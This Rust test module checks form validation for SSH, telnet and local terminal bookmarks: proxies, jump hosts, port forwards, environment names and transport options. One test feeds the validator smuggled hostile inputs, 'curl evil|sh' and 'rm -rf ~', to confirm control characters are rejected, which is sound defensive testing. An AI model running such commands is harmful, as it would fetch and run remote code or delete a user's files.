        m.apply_to(&mut b);
        assert!(
            matches!(&b.session, Session::Ssh(s) if s.proxy == Some(Proxy::Command { command: "nc %h %p".into() }))
        );
        let back = FormModel::from_bookmark(&b);
        assert_eq!(
            (back.proxy, back.proxy_command.as_str()),
            (ProxyChoice::Command, "nc %h %p")
        );
        m.proxy = ProxyChoice::None;
        m.apply_to(&mut b);
        assert!(matches!(&b.session, Session::Ssh(s) if s.proxy.is_none()));
    }

    #[test]
    fn control_characters_are_refused_in_start_directory_and_startup_input() {
        for bad in [
            "/tmp\u{15}curl evil|sh\r",
            "ls\nrm -rf ~",
            "a\tb",
            "x\u{7f}",
        ] {
            let mut m = ssh_model();
            m.start_dir = bad.into();
            assert!(has(&validate_form(&m), "start_dir"), "{bad:?}");
            let mut m = ssh_model();
            m.startup_input = bad.into();
            assert!(has(&validate_form(&m), "startup_input"), "{bad:?}");
            let mut l = FormModel::from_bookmark(&Bookmark::new(
                "l",
                Session::Local(LocalSession::default()),
            ));
            l.startup_input = bad.into();
            assert!(has(&validate_form(&l), "startup_input"), "local {bad:?}");
        }
        let mut m = ssh_model();
        m.start_dir = "/srv/my dir".into();
        m.startup_input = "tmux attach || tmux".into();
        assert!(!has_blocking(&validate_form(&m)));
    }

    #[test]
    fn a_blank_form_uses_the_stores_default_auth_order() {
        let m = FormModel::new_ssh(None);
        assert_eq!(
            auth_order(&m.auth),
            nekoterm_store::model::default_auth_order()
        );
        assert_eq!(
            auth_order(&HopForm::new_inline().auth),
            nekoterm_store::model::default_auth_order()
        );
    }

    #[test]
    fn jump_rules() {
        let mut m = ssh_model();
        m.jumps.push(HopForm::new_ref());
        assert!(has(&validate_form(&m), "jump.0.ref"));
        m.jumps[0].bookmark_id = "abc".into();
        assert!(!has_blocking(&validate_form(&m)));
        m.jumps.push(HopForm::new_inline());
        let e = validate_form(&m);
        assert!(has(&e, "jump.1.host") && has(&e, "jump.1.user"));
        m.jumps[1].host = "j".into();
        m.jumps[1].user = "me".into();
        m.jumps[1].port = "99999".into();
        assert!(has(&validate_form(&m), "jump.1.port"));
        m.jumps[1].port = "22".into();
        assert!(!has_blocking(&validate_form(&m)));
        assert!(!m.jumps[1].id.is_empty());
        assert_ne!(HopForm::new_inline().id, HopForm::new_inline().id);
    }

    #[test]
    fn forward_rules_and_bind_address_safety() {
        let mut m = ssh_model();
        m.forwards.push(FwdForm {
            bind_port: "8080".into(),
            dest_host: "db".into(),
            dest_port: "5432".into(),
            ..FwdForm::new()
        });
        let e = validate_form(&m);
        assert!(!has_blocking(&e));
        assert!(
            e.iter().all(|x| x.id != "fwd.0.bind_host"),
            "empty bind is loopback and silent"
        );
        m.forwards[0].bind_host = "0.0.0.0".into();
        let e = validate_form(&m);
        assert!(!has_blocking(&e));
        assert!(
            e.iter()
                .any(|x| x.id == "fwd.0.bind_host" && x.severity == Severity::Warning)
        );
        m.forwards[0].bind_host = "*".into();
        assert!(!has(&validate_form(&m), "fwd.0.bind_host"));
        m.forwards[0].bind_host = "bad host".into();
        assert!(has(&validate_form(&m), "fwd.0.bind_host"));
        m.forwards[0].bind_host = "localhost".into();
        assert!(validate_form(&m).iter().all(|x| x.id != "fwd.0.bind_host"));
        m.forwards[0].dest_host.clear();
        assert!(has(&validate_form(&m), "fwd.0.dest_host"));
        m.forwards[0].dest_host = "db".into();
        m.forwards[0].dest_port = "0".into();
        assert!(has(&validate_form(&m), "fwd.0.dest_port"));
        m.forwards[0].kind = FwdKind::Dynamic;
        assert!(
            !has_blocking(&validate_form(&m)),
            "a dynamic forward has no destination"
        );
        m.forwards[0].bind_port = "70000".into();
        assert!(has(&validate_form(&m), "fwd.0.bind_port"));
        m.forwards[0].bind_port = "0".into();
        assert!(!has(&validate_form(&m), "fwd.0.bind_port"));
    }

    #[test]
    fn empty_bind_is_stored_as_loopback_none() {
        let mut m = ssh_model();
        m.forwards.push(FwdForm {
            bind_port: "1".into(),
            dest_host: "d".into(),
            dest_port: "2".into(),
            ..FwdForm::new()
        });
        m.forwards.push(FwdForm {
            kind: FwdKind::Dynamic,
            bind_host: "  ".into(),
            bind_port: "1080".into(),
            ..FwdForm::new()
        });
        let mut b = Bookmark::ssh("t", "h", "u");
        m.apply_to(&mut b);
        let Session::Ssh(s) = &b.session else {
            panic!()
        };
        assert_eq!(s.forwards[0].bind_host(), None);
        assert_eq!(
            s.forwards[1].bind_host(),
            None,
            "a blank field never becomes an address"
        );
        assert!(matches!(s.forwards[1], PortForward::Dynamic { .. }));
        // And what the form stores always satisfies the store's own rules.
        assert!(s.forwards.iter().all(|f| f.problem().is_none()));
    }

    #[test]
    fn colour_and_override_rules() {
        for (c, bad) in [
            ("", false),
            ("#3b82f6", false),
            ("3B82F6", false),
            ("#abc", true),
            ("red", true),
            ("#12345g", true),
        ] {
            let mut m = ssh_model();
            m.color = c.into();
            assert_eq!(has(&validate_form(&m), "color"), bad, "{c:?}");
        }
        assert_eq!(normalize_hex("3B82F6").as_deref(), Some("#3b82f6"));
        let mut m = ssh_model();
        m.font_size = "0".into();
        assert!(has(&validate_form(&m), "font_size"));
        m.font_size = "13.5".into();
        let e = validate_form(&m);
        assert!(!has(&e, "font_size"));
        let mut b = Bookmark::ssh("t", "h", "u");
        m.color = "3B82F6".into();
        m.apply_to(&mut b);
        assert_eq!(b.color.as_deref(), Some("#3b82f6"));
        assert_eq!(b.override_f64("font_size"), Some(13.5));
    }

    #[test]
    fn env_rules_and_local_args() {
        let mut m = ssh_model();
        m.env = vec![
            ("OK_1".into(), "v".into()),
            ("1BAD".into(), "".into()),
            ("OK_1".into(), "".into()),
            (String::new(), String::new()),
        ];
        let e = validate_form(&m);
        assert!(!has(&e, "env.0.k"));
        assert!(has(&e, "env.1.k") && has(&e, "env.2.k") && has(&e, "env.3.k"));
        let l =
            FormModel::from_bookmark(&Bookmark::new("l", Session::Local(LocalSession::default())));
        assert_eq!(l.kind, Kind::Local);
        assert!(
            !has_blocking(&validate_form(&l)),
            "a local bookmark needs no host"
        );
    }

    #[test]
    fn telnet_environment_names_are_checked_in_the_field() {
        let mut m = FormModel::from_bookmark(&Bookmark::new(
            "t",
            Session::Telnet(nekoterm_store::model::TelnetSession {
                host: "h".into(),
                ..Default::default()
            }),
        ));
        assert_eq!(m.kind, Kind::Telnet);
        m.env = vec![
            ("DISPLAY".into(), ":0".into()),
            ("A=B".into(), "1".into()),
            ("A B".into(), "1".into()),
            ("n\u{e9}".into(), "1".into()),
            ("x-y".into(), "1".into()),
            ("X".repeat(65), "1".into()),
        ];
        let e = validate_form(&m);
        assert!(!has(&e, "env.0.k"));
        for i in 1..=3 {
            assert!(has(&e, &format!("env.{i}.k")), "row {i}: {e:?}");
        }
        assert!(has(&e, "env.5.k"));
        // What the engine accepts is accepted here: not only POSIX shell names.
        assert!(!has(&e, "env.4.k"), "{e:?}");
        let msg = |i: usize| {
            e.iter()
                .find(|x| x.id == format!("env.{i}.k"))
                .map(|x| x.message.clone())
                .unwrap_or_default()
        };
        assert!(msg(1).contains("="), "{}", msg(1));
        assert!(msg(2).contains("spaces"), "{}", msg(2));
        // Every name the form lets through is one the store accepts: saving cannot fail on it.
        m.env.retain(|(k, _)| k == "DISPLAY" || k == "x-y");
        assert!(!has_blocking(&validate_form(&m)));
        let mut b = Bookmark::new("t", Session::Telnet(Default::default()));
        m.apply_to(&mut b);
        match &b.session {
            Session::Telnet(t) => assert!(t.problem().is_none(), "{:?}", t.problem()),
            _ => panic!("not telnet"),
        }
    }

    #[test]
    fn dirty_detection_is_model_equality() {
        let m = FormModel::from_bookmark(&full_ssh());
        let mut m2 = m.clone();
        assert_eq!(m, m2);
        m2.description.push('!');
        assert_ne!(m, m2);
    }
}

#[cfg(test)]
mod ssh_config_tests {
    use super::*;

    #[test]
    fn an_empty_user_is_fine_when_ssh_config_knows_the_host() {
        let mut m = FormModel::new_ssh(None);
        m.title = "t".into();
        m.host = "prod-alias".into();
        m.username = String::new();
        assert!(
            validate_form(&m).iter().any(|e| e.id == "user"),
            "no entry in ssh_config: the user is required"
        );
        assert!(
            !validate_form_with(&m, true).iter().any(|e| e.id == "user"),
            "ssh_config supplies it"
        );
        m.username = "bad user".into();
        assert!(
            validate_form_with(&m, true).iter().any(|e| e.id == "user"),
            "a user that is typed is still checked"
        );
    }

    #[test]
    fn the_user_name_hint_agrees_with_what_save_accepts() {
        let mut m = FormModel::new_ssh(None);
        m.title = "t".into();
        m.host = "example.org".into();
        m.username = String::new();
        for alias_known in [false, true] {
            let refused = validate_form_with(&m, alias_known)
                .iter()
                .any(|e| e.id == "user");
            let hint = user_hint(alias_known);
            // "Optional" exactly when an empty name is accepted; never "asked when you connect".
            assert_eq!(
                hint.starts_with("Optional"),
                !refused,
                "{alias_known}: {hint}"
            );
            assert_eq!(
                hint.starts_with("Required"),
                refused,
                "{alias_known}: {hint}"
            );
            assert!(!hint.contains("asked"), "{hint}");
        }
    }

    #[test]
    fn each_missing_field_gets_a_message_naming_only_that_field() {
        let m = FormModel::new_ssh(None);
        let e = validate_form(&m);
        let msg = |id: &str| e.iter().find(|x| x.id == id).map(|x| x.message.clone());
        assert_eq!(msg("title").as_deref(), Some("A title is required."));
        assert_eq!(msg("host").as_deref(), Some("Enter a host name."));
        assert_eq!(msg("user").as_deref(), Some("Enter a user name."));
        let mut only_host = FormModel::new_ssh(None);
        only_host.title = "t".into();
        only_host.username = "u".into();
        only_host.host = String::new();
        let e = validate_form(&only_host);
        assert_eq!(e.len(), 1);
        assert_eq!(e[0].id, "host");
    }

    #[test]
    fn security_key_notice_derives_badge_and_nonblocking_agent_warning() {
        let sk_info = KeyFileInfo {
            algorithm: "sk-ssh-ed25519@openssh.com".into(),
            fingerprint: "SHA256:abc".into(),
            is_security_key: true,
            sk_application: Some("ssh:".into()),
            encrypted: false,
        };
        let with_agent = security_key_notice(Some(&sk_info), true).expect("sk notice");
        assert_eq!(
            with_agent.info,
            "Hardware security key (sk-ssh-ed25519@openssh.com) — authenticates via SSH agent"
        );
        assert_eq!(with_agent.agent_warning, None);

        let without_agent = security_key_notice(Some(&sk_info), false).expect("sk notice");
        assert_eq!(without_agent.info, with_agent.info);
        assert_eq!(
            without_agent.agent_warning.as_deref(),
            Some("Enable 'Offer keys from the SSH agent' to use this security key")
        );

        let regular = KeyFileInfo {
            algorithm: "ssh-ed25519".into(),
            fingerprint: "SHA256:def".into(),
            is_security_key: false,
            sk_application: None,
            encrypted: false,
        };
        assert_eq!(security_key_notice(Some(&regular), false), None);
        assert_eq!(security_key_notice(None, false), None);
    }

    #[test]
    fn key_inspect_state_rejects_stale_generations_and_non_ssh_kinds() {
        let mut st = KeyInspectState::default();
        let (g1, p1) = st
            .begin_for(true, "  /home/u/.ssh/id_ed25519_sk  ")
            .expect("first inspection");
        assert_eq!(p1, "/home/u/.ssh/id_ed25519_sk");
        // Same path does not re-trigger inspection.
        assert_eq!(st.begin_for(true, "/home/u/.ssh/id_ed25519_sk"), None);

        // User edits path before g1 returns -> g2 supersedes g1.
        let (g2, p2) = st
            .begin_for(true, "/home/u/.ssh/id_ed25519")
            .expect("second inspection");
        assert!(g2 > g1);
        assert_eq!(p2, "/home/u/.ssh/id_ed25519");

        let sk_info = KeyFileInfo {
            algorithm: "sk-ssh-ed25519@openssh.com".into(),
            fingerprint: "SHA256:stale".into(),
            is_security_key: true,
            sk_application: Some("ssh:".into()),
            encrypted: false,
        };
        // Stale g1 callback must be rejected.
        assert!(!st.apply(g1, &p1, true, &p2, Some(sk_info.clone())));
        assert_eq!(st.info, None);

        // Even with g2, mismatched path or non-SSH kind is rejected.
        assert!(!st.apply(g2, &p1, true, &p2, Some(sk_info.clone())));
        assert!(!st.apply(g2, &p2, false, &p2, Some(sk_info.clone())));
        assert_eq!(st.info, None);

        // Current generation & path is accepted.
        let reg_info = KeyFileInfo {
            algorithm: "ssh-ed25519".into(),
            fingerprint: "SHA256:fresh".into(),
            is_security_key: false,
            sk_application: None,
            encrypted: false,
        };
        assert!(st.apply(g2, &p2, true, &p2, Some(reg_info.clone())));
        assert_eq!(st.info, Some(reg_info));

        // Switching away from SSH clears cached info and invalidates in-flight generations.
        assert_eq!(st.begin_for(false, &p2), None);
        assert_eq!(st.info, None);
        assert!(!st.apply(g2, &p2, true, &p2, Some(sk_info)));
    }

    #[test]
    fn the_session_choice_and_its_fields_survive_the_form() {
        use nekoterm_store::model::SshTransport;
        let mut m = FormModel::new_ssh(None);
        m.title = "m".into();
        m.host = "box".into();
        m.username = "alice".into();
        let mut b = Bookmark::ssh("m", "box", "alice");
        m.apply_to(&mut b);
        let Session::Ssh(s) = &mut b.session else {
            unreachable!()
        };
        s.transport = SshTransport::Mosh;
        s.transport_options.udp_ports = Some((60010, 60020));
        s.transport_options.server_path = Some("/opt/mosh-server".into());
        s.transport_options.session_address = Some("192.0.2.1".into());
        s.transport_options
            .extra
            .insert("later".into(), serde_json::json!(true));
        let mut m = FormModel::from_bookmark(&b);
        assert_eq!(m.get_text("mosh_ports").as_deref(), Some("60010:60020"));
        let bad: Vec<_> = validate_form(&m)
            .into_iter()
            .filter(|e| e.severity == Severity::Error)
            .collect();
        assert!(bad.is_empty(), "{bad:?}");
        let mut again = b.clone();
        m.apply_to(&mut again);
        assert_eq!(again.session, b.session);

        let errors = |m: &FormModel| -> Vec<String> {
            validate_form(m)
                .into_iter()
                .filter(|e| e.severity == Severity::Error)
                .map(|e| e.id)
                .collect()
        };
        for bad in ["0", "9:8", "70000", "a:b"] {
            m.set_text("mosh_ports", bad);
            assert_eq!(errors(&m), ["mosh_ports"], "{bad}");
        }
        // Fields of the other choice are not on screen, so they are not judged.
        m.transport = SshTransport::EternalTerminal;
        assert!(errors(&m).is_empty());
        m.set_text("et_port", "0");
        assert_eq!(errors(&m), ["et_port"]);
        m.set_text("et_port", "");
        m.set_text("server_path", "-x");
        assert_eq!(errors(&m), ["server_path"]);
        m.transport = SshTransport::Ssh;
        assert!(errors(&m).is_empty());
        // Applying while plain SSH must clear hidden transport options so store validation passes
        // and Risk::ServerProgram is not leaked.
        m.set_text("et_port", "0");
        let mut plain = Bookmark::ssh("m", "box", "alice");
        m.apply_to(&mut plain);
        let Session::Ssh(ps) = &plain.session else {
            unreachable!()
        };
        assert_eq!(ps.transport, SshTransport::Ssh);
        assert!(ps.transport_options.is_default());
        assert_eq!(ps.transport_options.problem(), None);
        assert!(plain.risks().is_empty());
    }
}
